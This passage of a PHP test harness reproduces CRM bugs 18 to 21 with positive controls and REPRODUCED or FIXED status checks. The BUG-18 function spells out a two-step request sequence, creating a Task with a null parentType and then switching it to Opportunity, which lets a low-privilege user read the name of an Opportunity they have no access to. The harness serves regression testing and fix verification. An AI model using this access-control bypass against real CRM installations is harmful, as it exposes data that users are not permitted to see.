    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $secretOppName = 'BUG18_SECRET_ACQUISITION_OPP';
    $secretOpp = $em->createEntity(Opportunity::ENTITY_TYPE, [
        'name' => $secretOppName,
        'stage' => 'Prospecting',
    ]);
    $secretOppId = $secretOpp->getId();

    reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug18_low',
        $password,
        [
            Task::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_EDIT => Table::LEVEL_ALL,
            ],
            Account::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
            CaseObj::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
            Opportunity::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
            ],
        ],
    );

    $lowApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug18_low', $password);
    /** @var ServiceContainer $lowServices */
    $lowServices = $lowApp->getContainer()->get('recordServiceContainer');
    $taskSvc = $lowServices->get(Task::ENTITY_TYPE);

    // Positive control 1: direct create with parentType=Opportunity + parentId=secretOppId MUST throw Forbidden.
    $directCreateBlocked = false;
    try {
        $taskSvc->create((object) [
            'name' => 'BUG18 Direct Control Task',
            'parentType' => Opportunity::ENTITY_TYPE,
            'parentId' => $secretOppId,
        ], CreateParams::create());
    } catch (Forbidden) {
        $directCreateBlocked = true;
    }

    // Seed decoy readable Account & readable Case sharing $secretOppId (separate tables).
    $em->createEntity(Account::ENTITY_TYPE, [
        'id' => $secretOppId,
        'name' => 'BUG18 Decoy Readable Account',
    ]);
    $em->createEntity(CaseObj::ENTITY_TYPE, [
        'id' => $secretOppId,
        'name' => 'BUG18 Readable Case Control',
    ]);
    $victimTask = $taskSvc->create((object) [
        'name' => 'BUG18 ParentType Pivot Task',
        'parentType' => Account::ENTITY_TYPE,
        'parentId' => $secretOppId,
    ], CreateParams::create())->getEntity();
    $victimTaskId = $victimTask->getId();

    // Positive control 2: legitimate parentType-only change to readable Case sharing $secretOppId MUST succeed
    // (guards against an over-broad fix that rejects every parentType change unconditionally).
    $readablePivotSucceeded = false;
    try {
        $taskSvc->update($victimTaskId, (object) [
            'parentType' => CaseObj::ENTITY_TYPE,
        ], UpdateParams::create());
        $dbAfterReadable = (string) $em->getSqlExecutor()
            ->execute("SELECT parent_type FROM task WHERE id = '{$victimTaskId}'")
            ->fetchColumn();
        $readablePivotSucceeded = $dbAfterReadable === CaseObj::ENTITY_TYPE;
    } catch (Forbidden) {
        $readablePivotSucceeded = false;
    }

    // Bug check: unauthorized parentType-only pivot from Case -> unreadable Opportunity (parentId unchanged).
    $pivotBlocked = false;
    try {
        $taskSvc->update($victimTaskId, (object) [
            'parentType' => Opportunity::ENTITY_TYPE,
        ], UpdateParams::create());
    } catch (Forbidden) {
        $pivotBlocked = true;
    }

    $disclosedParentName = null;
    if (!$pivotBlocked) {
        $reloadedTask = $taskSvc->getEntity($victimTaskId);
        $rawName = $reloadedTask?->get('parentName');
        $disclosedParentName = is_string($rawName) ? $rawName : null;
    }

    $dbParentType = (string) $em->getSqlExecutor()
        ->execute("SELECT parent_type FROM task WHERE id = '{$victimTaskId}'")
        ->fetchColumn();

    // Real zero-collision 2-step production exploit (no colliding IDs in Account/Case tables):
    // Step 1: POST Task with parentId=<secretOpp2Id>, parentType=null (LinkCheck skips when parentType is null).
    // Step 2: PUT Task with parentType='Opportunity' only (parentId unchanged) -> leaks secretOpp2Name on unfixed HEAD.
    $secretOpp2Name = 'BUG18_ZERO_COLLISION_SECRET_OPP';
    $secretOpp2 = $em->createEntity(Opportunity::ENTITY_TYPE, [
        'name' => $secretOpp2Name,
        'stage' => 'Prospecting',
    ]);
    $secretOpp2Id = $secretOpp2->getId();
    $readableCase2Name = 'BUG18 Zero-Collision Readable Case';
    $readableCase2 = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => $readableCase2Name,
    ]);

    // Positive control 3: legitimate zero-collision 2-step null -> readable Case MUST succeed.
    $twoStepReadableSucceeded = false;
    try {
        $twoStepCtrlTask = $taskSvc->create((object) [
            'name' => 'BUG18 Zero-Collision Positive Control Task',
            'parentId' => $readableCase2->getId(),
            'parentType' => null,
        ], CreateParams::create())->getEntity();
        $taskSvc->update($twoStepCtrlTask->getId(), (object) [
            'parentType' => CaseObj::ENTITY_TYPE,
        ], UpdateParams::create());
        $twoStepCtrlReloaded = $taskSvc->getEntity($twoStepCtrlTask->getId());
        $twoStepReadableSucceeded = $twoStepCtrlReloaded !== null
            && $twoStepCtrlReloaded->get('parentType') === CaseObj::ENTITY_TYPE
            && $twoStepCtrlReloaded->get('parentName') === $readableCase2Name;
    } catch (Forbidden|BadRequest) {
        $twoStepReadableSucceeded = false;
    }

    $twoStepBlocked = false;
    $twoStepTaskId = null;
    $twoStepDbParentType = null;
    $twoStepDisclosedName = null;
    try {
        $twoStepTask = $taskSvc->create((object) [
            'name' => 'BUG18 Zero-Collision 2-Step Exploit Task',
            'parentId' => $secretOpp2Id,
            'parentType' => null,
        ], CreateParams::create())->getEntity();
        $twoStepTaskId = $twoStepTask->getId();
        $taskSvc->update($twoStepTaskId, (object) [
            'parentType' => Opportunity::ENTITY_TYPE,
        ], UpdateParams::create());
    } catch (Forbidden|BadRequest) {
        $twoStepBlocked = true;
    }

    if ($twoStepTaskId !== null) {
        $rawTwoStepType = $em->getSqlExecutor()
            ->execute("SELECT parent_type FROM task WHERE id = '{$twoStepTaskId}'")
            ->fetchColumn();
        $twoStepDbParentType = is_string($rawTwoStepType) ? $rawTwoStepType : null;
        if (!$twoStepBlocked) {
            $reloadedTwoStep = $taskSvc->getEntity($twoStepTaskId);
            $rawTwoStepName = $reloadedTwoStep?->get('parentName');
            $twoStepDisclosedName = is_string($rawTwoStepName) ? $rawTwoStepName : null;
        }
    }

    $collisionReproduced = !$pivotBlocked && $dbParentType === Opportunity::ENTITY_TYPE;
    $twoStepReproduced = !$twoStepBlocked && $twoStepDbParentType === Opportunity::ENTITY_TYPE;
    $collisionFixed = $pivotBlocked && $dbParentType === CaseObj::ENTITY_TYPE;
    $twoStepFixed = $twoStepBlocked && $twoStepDbParentType !== Opportunity::ENTITY_TYPE;

    if (!$directCreateBlocked || !$readablePivotSucceeded || !$twoStepReadableSucceeded) {
        $status = 'ERROR';
    } elseif ($collisionReproduced || $twoStepReproduced) {
        $status = 'REPRODUCED';
    } elseif ($collisionFixed && $twoStepFixed) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_18_ID,
        'status' => $status,
        'expected' => 'Direct linking to unreadable Opportunity throws Forbidden and legitimate parentType-only '
            . 'updates (both Case pivot and zero-collision null->Case) succeed (positive controls), while BOTH '
            . 'Case->Opportunity pivot and real zero-collision 2-step null->Opportunity updates throw Forbidden '
            . 'without disclosing secret parentName.',
        'actual' => sprintf(
            'controls(directBlocked=%s, readablePivot=%s, twoStepReadable=%s); '
            . 'collisionPivot(blocked=%s, dbType=%s, leakedName=%s); '
            . 'zeroCollision2Step(blocked=%s, dbType=%s, leakedName=%s).',
            $directCreateBlocked ? 'YES' : 'NO',
            $readablePivotSucceeded ? 'YES' : 'NO',
            $twoStepReadableSucceeded ? 'YES' : 'NO',
            $pivotBlocked ? 'YES' : 'NO',
            $dbParentType,
            $disclosedParentName ?? 'null',
            $twoStepBlocked ? 'YES' : 'NO',
            $twoStepDbParentType ?? 'null',
            $twoStepDisclosedName ?? 'null',
        ),
        'evidence' => [
            'secretOppId' => $secretOppId,
            'secretOpp2Id' => $secretOpp2Id,
            'victimTaskId' => $victimTaskId,
            'twoStepTaskId' => $twoStepTaskId,
            'directCreateBlocked' => $directCreateBlocked,
            'readablePivotSucceeded' => $readablePivotSucceeded,
            'twoStepReadableSucceeded' => $twoStepReadableSucceeded,
            'pivotBlocked' => $pivotBlocked,
            'dbParentType' => $dbParentType,
            'disclosedParentName' => $disclosedParentName,
            'leakedSecretName' => $disclosedParentName === $secretOppName,
            'twoStepBlocked' => $twoStepBlocked,
            'twoStepDbParentType' => $twoStepDbParentType,
            'twoStepDisclosedName' => $twoStepDisclosedName,
            'twoStepLeakedSecretName' => $twoStepDisclosedName === $secretOpp2Name,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-19: Soft-deleting and restoring a Pipeline with cascadeRemoval stages scrambles
 * PipelineStage.order into colliding duplicates (due to Hooks\PipelineStage\Order::afterRemove)
 * and leaves PipelineDataProvider's persistent 'pipelines' cache stale in fresh processes.
 *
 * @return array<string, mixed>
 */
function runBug19PipelineCascadeRestoreOrderAndCache(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_19_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Metadata $rootMetadata */
    $rootMetadata = $setupApp->getContainer()->get('metadata');
    /** @var DataManager $rootDataManager */
    $rootDataManager = $setupApp->getContainer()->get('dataManager');

    $prevPipelinesEnabled = $rootMetadata->get(['scopes', Opportunity::ENTITY_TYPE, 'pipelines']);

    try {
        $rootMetadata->set('scopes', Opportunity::ENTITY_TYPE, ['pipelines' => true]);
        $rootMetadata->save();
        $rootDataManager->clearCache();

        $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
        /** @var ServiceContainer $adminServices */
        $adminServices = $adminApp->getContainer()->get('recordServiceContainer');
        $pipelineSvc = $adminServices->get(Pipeline::ENTITY_TYPE);
        $stageSvc = $adminServices->get(PipelineStage::ENTITY_TYPE);

        $pipeline = $pipelineSvc->create((object) [
            Pipeline::FIELD_ENTITY_TYPE => Opportunity::ENTITY_TYPE,
            'name' => 'BUG19 Cascade Restore Pipeline',
            Pipeline::FIELD_STATUS => Pipeline::STATUS_ACTIVE,
            Pipeline::FIELD_IS_AVAILABLE_FOR_ALL => true,
        ], CreateParams::create());
        $pipelineId = $pipeline->getId();

        $fetchStageOrderMap = static function () use ($em, $pipelineId): array {
            $rows = $em->getSqlExecutor()
                ->execute(
                    "SELECT id, `order` FROM pipeline_stage WHERE pipeline_id = '{$pipelineId}'"
                    . " AND deleted = 0 ORDER BY `order` ASC, id ASC"
                )
                ->fetchAll(\PDO::FETCH_ASSOC);
            /** @var array<string, int> $map */
            $map = [];
            foreach ($rows as $row) {
                if (is_array($row) && isset($row['id'], $row['order'])) {
                    $map[(string) $row['id']] = (int) $row['order'];
                }
            }

            return $map;
        };

        // Pipeline::create() for Opportunity auto-populates its default stages; if none were auto-created,
        // seed 6 stages explicitly so the cascade-delete + restore order check is always non-vacuous.
        $stageOrderMapBefore = $fetchStageOrderMap();
        if (count($stageOrderMapBefore) < 4) {
            foreach ([0, 1, 2, 3, 4, 5] as $ord) {
                $stageSvc->create((object) [
                    PipelineStage::ATTR_PIPELINE_ID => $pipelineId,
                    PipelineStage::FIELD_NAME => "BUG19 Stage {$ord}",
                    PipelineStage::FIELD_MAPPED_STATUS => 'Prospecting',
                    PipelineStage::FIELD_ORDER => $ord,
                ], CreateParams::create());
            }
            $stageOrderMapBefore = $fetchStageOrderMap();
        }
        $expectedStageIds = array_keys($stageOrderMapBefore);
        $expectedOrders = array_values($stageOrderMapBefore);
        $expectedStageCount = count($expectedOrders);

        /** @return ?list<string> */
        $getCachedStageIdsInFreshProcess = static function () use ($applicationParams, $pipelineId): ?array {
            $freshApp = new Application($applicationParams);
            $freshApp->setupSystemUser();
            /** @var PipelineDataProvider $provider */
            $provider = $freshApp->getContainer()->getByClass(PipelineDataProvider::class);
            $byEntity = $provider->get();
            foreach ($byEntity[Opportunity::ENTITY_TYPE] ?? [] as $pData) {
                if ($pData->id === $pipelineId) {
                    return array_values(array_map(static fn ($s): string => $s->id, $pData->stages));
                }
            }

            return null;
        };

        $cachedStageIdsBeforeDelete = $getCachedStageIdsInFreshProcess();
        $inCacheBeforeDelete = $cachedStageIdsBeforeDelete === $expectedStageIds;

        // Soft-delete Pipeline (cascades to PipelineStages) -> verify removed from cache, then restoreDeleted().
        $pipelineSvc->delete($pipelineId, DeleteParams::create());
        $deletedStagesCount = (int) $em->getSqlExecutor()
            ->execute("SELECT COUNT(*) FROM pipeline_stage WHERE pipeline_id = '{$pipelineId}' AND deleted = 1")
            ->fetchColumn();
        // Warm fresh cache while deleted so stale cache after restore is observable.
        $inCacheWhileDeleted = $getCachedStageIdsInFreshProcess() !== null;

        $pipelineSvc->restoreDeleted($pipelineId);

        $stageOrderMapAfter = $fetchStageOrderMap();
        $ordersAfterRestore = array_values($stageOrderMapAfter);
        $cachedStageIdsAfterRestore = $getCachedStageIdsInFreshProcess();
        $inCacheAfterRestore = $cachedStageIdsAfterRestore === $expectedStageIds;

        // Positive control: deleting a single middle stage from an ACTIVE (non-deleted) Pipeline
        // MUST still compact remaining stage orders via Hooks\PipelineStage\Order::afterRemove().
        // Guards against an over-broad fix that disables/deletes Order::afterRemove() altogether.
        $ctrlPipeline = $pipelineSvc->create((object) [
            Pipeline::FIELD_ENTITY_TYPE => Opportunity::ENTITY_TYPE,
            'name' => 'BUG19 Active Stage-Delete Reorder Control',
            Pipeline::FIELD_STATUS => Pipeline::STATUS_ACTIVE,
            Pipeline::FIELD_IS_AVAILABLE_FOR_ALL => true,
        ], CreateParams::create());
        $ctrlPipelineId = $ctrlPipeline->getId();
        $fetchCtrlStageRows = static function () use ($em, $ctrlPipelineId): array {
            $rows = $em->getSqlExecutor()
                ->execute(
                    "SELECT id, `order` FROM pipeline_stage WHERE pipeline_id = '{$ctrlPipelineId}'"
                    . " AND deleted = 0 ORDER BY `order` ASC, id ASC"
                )
                ->fetchAll(\PDO::FETCH_ASSOC);
            /** @var array<string, int> $map */
            $map = [];
            foreach ($rows as $row) {
                if (is_array($row) && isset($row['id'], $row['order'])) {
                    $map[(string) $row['id']] = (int) $row['order'];
                }
            }

            return $map;
        };
        $ctrlBefore = $fetchCtrlStageRows();
        if (count($ctrlBefore) < 3) {
            foreach ([0, 1, 2] as $ord) {
                $stageSvc->create((object) [
                    PipelineStage::ATTR_PIPELINE_ID => $ctrlPipelineId,
                    PipelineStage::FIELD_NAME => "BUG19 Ctrl Stage {$ord}",
                    PipelineStage::FIELD_MAPPED_STATUS => 'Prospecting',
                    PipelineStage::FIELD_ORDER => $ord,
                ], CreateParams::create());
            }
            $ctrlBefore = $fetchCtrlStageRows();
        }
        $ctrlIdsBefore = array_keys($ctrlBefore);
        $ctrlMiddleStageId = $ctrlIdsBefore[1];
        $stageSvc->delete($ctrlMiddleStageId, DeleteParams::create());
        $ctrlAfter = $fetchCtrlStageRows();
        $ctrlOrdersAfter = array_values($ctrlAfter);
        $ctrlExpectedLen = count($ctrlBefore) - 1;
        // MoveService::reOrder() compacts to 1..N (1-indexed), while BeforeSave uses 0..N-1;
        // accept either contiguous compaction while rejecting gapped orders (e.g. [0,2,3,4,5]) if afterRemove() is disabled.
        $activeSingleDeleteCompactedOk = count($ctrlBefore) >= 3
            && count($ctrlAfter) === $ctrlExpectedLen
            && (
                $ctrlOrdersAfter === range(1, $ctrlExpectedLen)
                || $ctrlOrdersAfter === range(0, $ctrlExpectedLen - 1)
            );
    } finally {
        reproRunCleanupSteps(
            static function () use ($rootMetadata, $prevPipelinesEnabled): void {
                if ($prevPipelinesEnabled === null) {
                    $rootMetadata->delete('scopes', Opportunity::ENTITY_TYPE, ['pipelines']);
                } else {
                    $rootMetadata->set('scopes', Opportunity::ENTITY_TYPE, ['pipelines' => $prevPipelinesEnabled]);
                }
                $rootMetadata->save();
            },
            static function () use ($rootDataManager): void {
                $rootDataManager->clearCache();
            },
        );
    }

    $ordersIntact = $stageOrderMapAfter === $stageOrderMapBefore;
    $cacheFresh = $inCacheAfterRestore;

    if (
        !$inCacheBeforeDelete
        || $expectedStageCount < 4
        || $deletedStagesCount !== $expectedStageCount
        || $inCacheWhileDeleted
        || !$activeSingleDeleteCompactedOk
    ) {
        $status = 'ERROR';
    } elseif (!$ordersIntact || !$cacheFresh) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_19_ID,
        'status' => $status,
        'expected' => 'Deleting a single stage on an active Pipeline still compacts stage orders (positive control), '
            . 'and restoring a soft-deleted multi-stage Pipeline preserves exact stage-ID->order mapping ['
            . implode(',', $expectedOrders)
            . '] and refreshes PipelineDataProvider cache with all restored stages in identical order.',
        'actual' => sprintf(
            'inCacheBefore=%s, stageCount=%d, deletedStages=%d, inCacheWhileDeleted=%s, activeStageDeleteCompacted=%s([%s]); '
            . 'afterRestore: stageMapIntact=%s (orders=[%s]), cachedStagesMatch=%s (cachedCount=%d).',
            $inCacheBeforeDelete ? 'YES' : 'NO',
            $expectedStageCount,
            $deletedStagesCount,
            $inCacheWhileDeleted ? 'YES' : 'NO',
            $activeSingleDeleteCompactedOk ? 'YES' : 'NO',
            implode(',', $ctrlOrdersAfter),
            $ordersIntact ? 'YES' : 'NO',
            implode(',', $ordersAfterRestore),
            $inCacheAfterRestore ? 'YES' : 'NO',
            $cachedStageIdsAfterRestore !== null ? count($cachedStageIdsAfterRestore) : 0,
        ),
        'evidence' => [
            'pipelineId' => $pipelineId,
            'ctrlPipelineId' => $ctrlPipelineId,
            'activeSingleDeleteCompactedOk' => $activeSingleDeleteCompactedOk,
            'ctrlOrdersAfter' => $ctrlOrdersAfter,
            'inCacheBeforeDelete' => $inCacheBeforeDelete,
            'stageOrderMapBefore' => $stageOrderMapBefore,
            'deletedStagesCount' => $deletedStagesCount,
            'inCacheWhileDeleted' => $inCacheWhileDeleted,
            'stageOrderMapAfter' => $stageOrderMapAfter,
            'ordersIntact' => $ordersIntact,
            'cachedStageIdsAfterRestore' => $cachedStageIdsAfterRestore,
            'inCacheAfterRestore' => $inCacheAfterRestore,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-20: Import::importRow() omits SaveOption::CREATED_BY_ID / MODIFIED_BY_ID when saving
 * imported records, so records imported via Import\Jobs\RunIdle (under setupSystemUser) get
 * created_by_id = 'system' and lock read=own users out of their own newly imported records.
 *
 * @return array<string, mixed>
 */
function runBug20ImportRunIdleCreatedBySystem(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_20_ID];
    $password = 'Bug20Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    // Use Template (importable=true, acl=true, has createdBy, no assignedUser) so DefaultOwnershipChecker::checkOwn()
    // evaluates ownership purely via created_by_id.
    $ownUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug20_own',
        $password,
        [
            Template::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_EDIT => Table::LEVEL_OWN,
            ],
            ImportEntity::ENTITY_TYPE => true,
        ],
    );
    $ownUserId = $ownUser->getId();

    $userApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug20_own', $password);
    /** @var EntityManager $userEm */
    $userEm = $userApp->getContainer()->getByClass(EntityManager::class);
    /** @var User $ownLoggedInUser */
    $ownLoggedInUser = $userApp->getContainer()->getByClass(User::class);
    /** @var ServiceContainer $userServices */
    $userServices = $userApp->getContainer()->get('recordServiceContainer');
    $userTemplateSvc = $userServices->get(Template::ENTITY_TYPE);

    // Positive control: synchronous import as $ownLoggedInUser sets created_by_id = $ownUserId and user can read it.
    $syncName = 'BUG20_SYNC_OWN_TEMPLATE';
    $syncAtt = reproCreateCsvAttachment($userEm, 'bug20-sync.csv', "name,entityType\n{$syncName},Account\n");
    $syncImport = $userApp->getInjectableFactory()->create(ImportTool::class)
        ->setEntityType(Template::ENTITY_TYPE)
        ->setAttributeList(['name', 'entityType'])
        ->setAttachmentId($syncAtt->getId())
        ->setParams(
            ImportParams::create()
                ->withAction(ImportParams::ACTION_CREATE)
                ->withHeaderRow(true)
                ->withSkipDuplicateChecking(true)
                ->withIdleMode(false)
        )
        ->setUser($ownLoggedInUser);
    $syncImport->run();

    $syncRow = $em->getSqlExecutor()
        ->execute("SELECT id, created_by_id FROM template WHERE name = '{$syncName}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $syncId = is_array($syncRow) && isset($syncRow['id']) ? (string) $syncRow['id'] : '';
    $syncCreatedBy = is_array($syncRow) && isset($syncRow['created_by_id']) ? (string) $syncRow['created_by_id'] : '';
    $canReadSync = false;
    if ($syncId !== '') {
        try {
            $ent = $userTemplateSvc->getEntity($syncId);
            $canReadSync = $ent !== null && $ent->getId() === $syncId;
        } catch (Forbidden) {
            $canReadSync = false;
        }
    }

    // Bug check: idle import schedules Import\Jobs\RunIdle -> execute in fresh setupSystemUser() cron Application.
    $idleName = 'BUG20_IDLE_OWN_TEMPLATE';
    $idleAtt = reproCreateCsvAttachment($userEm, 'bug20-idle.csv', "name,entityType\n{$idleName},Account\n");
    $idleResult = $userApp->getInjectableFactory()->create(ImportTool::class)
        ->setEntityType(Template::ENTITY_TYPE)
        ->setAttributeList(['name', 'entityType'])
        ->setAttachmentId($idleAtt->getId())
        ->setParams(
            ImportParams::create()
                ->withAction(ImportParams::ACTION_CREATE)
                ->withHeaderRow(true)
                ->withSkipDuplicateChecking(true)
                ->withIdleMode(true)
        )
        ->setUser($ownLoggedInUser)
        ->run();
    $idleImportId = $idleResult->getId();

    $findPendingRunIdleJobId = static function (?string $targetImportId) use ($em): string {
        if ($targetImportId === null || $targetImportId === '') {
            throw new RuntimeException('BUG-20 setup failed: idle ImportResult returned empty importId.');
        }
        $pendingJobs = $em->getRDBRepositoryByClass(JobEntity::class)
            ->where([
                'className' => ImportRunIdleJob::class,
                'status' => JobStatus::PENDING,
            ])
            ->order('number', 'DESC')
            ->find();
        foreach ($pendingJobs as $job) {
            $jobData = $job->getData();
            if (isset($jobData->importId) && (string) $jobData->importId === $targetImportId) {
                return $job->getId();
            }
        }

        throw new RuntimeException("BUG-20 setup failed: no pending RunIdle job queued for import {$targetImportId}.");
    };

    $createJobId = $findPendingRunIdleJobId($idleImportId);

    $cronApp = new Application($applicationParams);
    $cronApp->setupSystemUser();
    /** @var EntityManager $cronEm */
    $cronEm = $cronApp->getContainer()->getByClass(EntityManager::class);
    /** @var ?JobEntity $createJobEntity */
    $createJobEntity = $cronEm->getRDBRepositoryByClass(JobEntity::class)->getById($createJobId);
    if ($createJobEntity === null) {
        throw new RuntimeException("BUG-20 setup failed: queued RunIdle Job {$createJobId} not found.");
    }
    $cronApp->getInjectableFactory()->create(JobRunner::class)->runThrowingException($createJobEntity);
    /** @var ?JobEntity $createJobAfter */
    $createJobAfter = $cronEm->getRDBRepositoryByClass(JobEntity::class)->getById($createJobId);
    if ($createJobAfter === null || $createJobAfter->getStatus() !== JobStatus::SUCCESS) {
        throw new RuntimeException(sprintf(
            'BUG-20 failed: RunIdle create Job %s status=%s (expected Success).',
            $createJobId,
            $createJobAfter?->getStatus() ?? 'missing',
        ));
    }

    $idleRow = $em->getSqlExecutor()
        ->execute("SELECT id, created_by_id, modified_by_id FROM template WHERE name = '{$idleName}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $idleId = is_array($idleRow) && isset($idleRow['id']) ? (string) $idleRow['id'] : '';
    $idleCreatedBy = is_array($idleRow) && isset($idleRow['created_by_id']) ? (string) $idleRow['created_by_id'] : '';
    $idleModifiedBy = is_array($idleRow) && isset($idleRow['modified_by_id']) ? (string) $idleRow['modified_by_id'] : '';

    $canReadIdle = false;
    $readIdleForbidden = false;
    if ($idleId !== '') {
        $userAppAfter = reproBootAuthenticatedApp($applicationParams, 'repro_bug20_own', $password);
        /** @var ServiceContainer $userServicesAfter */
        $userServicesAfter = $userAppAfter->getContainer()->get('recordServiceContainer');
        try {
            $ent = $userServicesAfter->get(Template::ENTITY_TYPE)->getEntity($idleId);
            $canReadIdle = $ent !== null && $ent->getId() === $idleId;
        } catch (Forbidden) {
            $readIdleForbidden = true;
        }
    }

    // Bug check B (ACTION_UPDATE): idle update of the existing $syncName Template via Import\Jobs\RunIdle
    // must stamp modified_by_id = $ownUserId (not 'system').
    $updatedBody = 'BUG20_IDLE_UPDATED_BODY';
    $idleUpdAtt = reproCreateCsvAttachment(
        $userEm,
        'bug20-idle-update.csv',
        "name,entityType,body\n{$syncName},Account,{$updatedBody}\n",
    );
    $idleUpdResult = $userApp->getInjectableFactory()->create(ImportTool::class)
        ->setEntityType(Template::ENTITY_TYPE)
        ->setAttributeList(['name', 'entityType', 'body'])
        ->setAttachmentId($idleUpdAtt->getId())
        ->setParams(
            ImportParams::create()
                ->withAction(ImportParams::ACTION_UPDATE)
                ->withUpdateBy([0])
                ->withHeaderRow(true)
                ->withSkipDuplicateChecking(true)
                ->withIdleMode(true)
        )
        ->setUser($ownLoggedInUser)
        ->run();
    $idleUpdateImportId = $idleUpdResult->getId();

    $updJobId = $findPendingRunIdleJobId($idleUpdateImportId);

    $cronAppUpd = new Application($applicationParams);
    $cronAppUpd->setupSystemUser();
    /** @var EntityManager $cronUpdEm */
    $cronUpdEm = $cronAppUpd->getContainer()->getByClass(EntityManager::class);
    /** @var ?JobEntity $updJobEntity */
    $updJobEntity = $cronUpdEm->getRDBRepositoryByClass(JobEntity::class)->getById($updJobId);
    if ($updJobEntity === null) {
        throw new RuntimeException("BUG-20 setup failed: queued RunIdle update Job {$updJobId} not found.");
    }
    $cronAppUpd->getInjectableFactory()->create(JobRunner::class)->runThrowingException($updJobEntity);
    /** @var ?JobEntity $updJobAfter */
    $updJobAfter = $cronUpdEm->getRDBRepositoryByClass(JobEntity::class)->getById($updJobId);
    if ($updJobAfter === null || $updJobAfter->getStatus() !== JobStatus::SUCCESS) {
        throw new RuntimeException(sprintf(
            'BUG-20 failed: RunIdle update Job %s status=%s (expected Success).',
            $updJobId,
            $updJobAfter?->getStatus() ?? 'missing',
        ));
    }

    $updRow = $em->getSqlExecutor()
        ->execute("SELECT body, modified_by_id FROM template WHERE id = '{$syncId}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $idleUpdateBody = is_array($updRow) && isset($updRow['body']) ? (string) $updRow['body'] : '';
    $idleUpdateModifiedBy = is_array($updRow) && isset($updRow['modified_by_id']) ? (string) $updRow['modified_by_id'] : '';
    $idleUpdateApplied = $idleUpdateBody === $updatedBody;

    $controlPassed = $syncId !== '' && $syncCreatedBy === $ownUserId && $canReadSync;
    if (!$controlPassed || $idleId === '' || !$idleUpdateApplied) {
        $status = 'ERROR';
    } elseif ($idleCreatedBy === 'system' || !$canReadIdle || $idleUpdateModifiedBy === 'system') {
        $status = 'REPRODUCED';
    } elseif ($idleCreatedBy === $ownUserId && $idleUpdateModifiedBy === $ownUserId) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_20_ID,
        'status' => $status,
        'expected' => 'Synchronous Template import sets created_by_id=userId (positive control), background '
            . 'Import\\Jobs\\RunIdle ACTION_CREATE persists created_by_id=userId (allowing read=own user '
            . 'to read it), and background ACTION_UPDATE persists modified_by_id=userId (not system).',
        'actual' => sprintf(
            'syncControl(createdBy=%s, canRead=%s); idleCreate(templateId=%s, createdBy=%s, canRead=%s, '
            . 'threwForbidden=%s); idleUpdate(applied=%s, modifiedBy=%s).',
            $syncCreatedBy,
            $canReadSync ? 'YES' : 'NO',
            $idleId,
            $idleCreatedBy,
            $canReadIdle ? 'YES' : 'NO',
            $readIdleForbidden ? 'YES' : 'NO',
            $idleUpdateApplied ? 'YES' : 'NO',
            $idleUpdateModifiedBy,
        ),
        'evidence' => [
            'ownUserId' => $ownUserId,
            'syncTemplateId' => $syncId,
            'syncCreatedBy' => $syncCreatedBy,
            'canReadSync' => $canReadSync,
            'idleImportId' => $idleImportId,
            'idleTemplateId' => $idleId,
            'idleCreatedBy' => $idleCreatedBy,
            'idleModifiedBy' => $idleModifiedBy,
            'canReadIdle' => $canReadIdle,
            'readIdleForbidden' => $readIdleForbidden,
            'idleUpdateImportId' => $idleUpdateImportId,
            'idleUpdateApplied' => $idleUpdateApplied,
            'idleUpdateModifiedBy' => $idleUpdateModifiedBy,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-21: SendScheduledEmails neither checks $user->isActive() nor entity read/edit ACL,
 * and SendService::send() omits SaveOption::MODIFIED_BY_ID so sent scheduled emails are
 * stamped with modified_by_id='system'.
 *
 * @return array<string, mixed>
 */
function runBug21ScheduledEmailsDeactivatedAndSystemModifier(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_21_ID];
    $password = 'Bug21Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $restoreSmtp = reproEnableTempSystemSmtp($setupApp, 'bug21-system@example.com');

    $emailIds = [];
    try {
        $activeUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug21_active',
            $password,
            [
                Email::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_OWN,
                    Table::ACTION_EDIT => Table::LEVEL_OWN,
                ],
            ],
        );
        $activeUser->set('emailAddress', 'bug21-active@example.com');
        $em->saveEntity($activeUser);

        $deactivatedUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug21_inactive',
            $password,
            [
                Email::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
